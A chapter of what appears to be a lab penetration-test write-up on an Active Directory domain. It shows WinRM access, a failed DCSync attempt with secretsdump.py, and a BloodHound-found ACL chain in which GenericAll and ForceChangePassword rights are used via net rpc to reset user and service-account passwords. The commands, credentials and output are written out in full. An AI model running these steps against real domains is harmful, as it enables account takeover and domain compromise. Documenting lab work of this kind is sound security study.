# 4. Lateral Movement & ACL Abuse Chain

## Confirming access level for a.harris

```bash
nxc smb 10.1.100.241 -u a.harris -p 'Welcome2025!@' --shares

# Result
SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@
SMB         10.1.100.241    445    DC01             [*] Enumerated shares
SMB         10.1.100.241    445    DC01             Share           Permissions     Type       Remark
SMB         10.1.100.241    445    DC01             -----           -----------     ----       ------
SMB         10.1.100.241    445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.100.241    445    DC01             C$                              DISKTREE   Default share
SMB         10.1.100.241    445    DC01             Human Resources READ            DISKTREE
SMB         10.1.100.241    445    DC01             IPC$            READ            IPC        Remote IPC
SMB         10.1.100.241    445    DC01             NETLOGON        READ            DISKTREE   Logon server share
SMB         10.1.100.241    445    DC01             SYSVOL          READ            DISKTREE   Logon server share
```

```bash
nxc winrm 10.1.100.241 -u a.harris -p 'Welcome2025!@'

#Result
WINRM       10.1.100.241    5985   DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local)
WINRM       10.1.100.241    5985   DC01             [+] WELCOME.local\a.harris:Welcome2025!@ (Pwn3d!)


```

WinRM returned nxc's `(Pwn3d!)` marker, indicating successful remote command
execution. This was **initially over-interpreted as admin-equivalent access** — it
is not. `(Pwn3d!)` only confirms WinRM execution succeeded, which merely requires
membership in `BUILTIN\Remote Management Users`. See
[06-mistakes-and-lessons.md](06-mistakes-and-lessons.md) for the full correction.

ran this command `evil-winrm-py -i 10.1.100.241 -u a.harris -p 'Welcome2025!@'`

Confirmed directly via shell:

```powershell
evil-winrm-py PS C:\Users\a.harris\Documents> whoami /all

USER INFORMATION
----------------

User Name        SID
================ =============================================
welcome\a.harris S-1-5-21-141921413-1529318470-1830575104-1110


GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                           Attributes
=========================================== ================ ============================================= ==================================================
Everyone                                    Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554
 Mandatory group, Enabled by default, Enabled group
WELCOME\HR                                  Group            S-1-5-21-141921413-1529318470-1830575104-1103 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448
```

```
BUILTIN\Remote Management Users   Alias
WELCOME\HR                        Group  (custom, non-default)
```

No `BUILTIN\Administrators`, `Domain Admins`, or `Enterprise Admins`. This is a
standard HR user with WinRM access and nothing more — confirmed further by:

```powershell
net localgroup Administrators

# Result
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
Domain Admins
Enterprise Admins
The command completed successfully.

```

`a.harris` not present, directly or nested. A `secretsdump.py` DCSync attempt against
this account failed (`rpc_s_access_denied`, `ERROR_DS_DRA_BAD_DN`) —
expected behavior for a non-replication-privileged account, not a bug to work around.

```bash
secretsdump.py WELCOME.local/a.harris:'Welcome2025!@'@10.1.100.241

# Result
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[-] DRSR SessionError: code: 0x20f7 - ERROR_DS_DRA_BAD_DN - The distinguished name specified for this replication operation is invalid.
[*] Something went wrong with the DRSUAPI approach. Try again with -use-vss parameter
[*] Cleaning up...
```

## BloodHound: finding the real path

With `a.harris` marked as Owned in the BloodHound GUI, **Shortest Paths from Owned
Principals** revealed a two-hop ACL abuse chain:

```
HR group --(GenericAll)--> i.park (user)
i.park --(member of)--> HELPDESK group
HELPDESK group --(ForceChangePassword)--> svc_ca
HELPDESK group --(ForceChangePassword)--> svc_web
```

<img src="a-harris.png" width="400" alt="a.harris node"><img src="i-park.png" width="400" alt="i.park node">

## Exploiting the chain

**Step 1 — HR's GenericAll lets a.harris reset i.park's password:**

```bash
net rpc password "i.park" "NewPassword123!" -U WELCOME.local/a.harris%'Welcome2025!@' -S 10.1.100.241
```

Confirmed:

```bash
nxc smb 10.1.100.241 -u i.park -p 'NewPassword123!'

# Result
SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\i.park:NewPassword123!

```

```
[+] WELCOME.local\i.park:NewPassword123!
```

**Step 2 — HELPDESK's ForceChangePassword lets i.park reset svc_ca:**

```bash
net rpc password "svc_ca" "NewPassword123!" -U WELCOME.local/i.park%'NewPassword123!' -S 10.1.100.241
```

> **Important distinction for the report:** both of these are **password resets**,
> not credential theft. `GenericAll`/`ForceChangePassword` allow setting a _new_
> password without knowing the old one — the original passwords for `i.park` and
> `svc_ca` were never recovered and no longer exist. On a real client engagement,
> this is a disruptive, visible action (the real account owner is locked out) that
> should be flagged and coordinated with the client before execution, not treated as
> a routine recon step.

`svc_ca` was chosen over `svc_web` specifically because it holds enrollment rights
on the ESC1-vulnerable `Welcome-Template` identified during enumeration.

---

[Next: Domain Compromise →](05-domain-compromise.md)
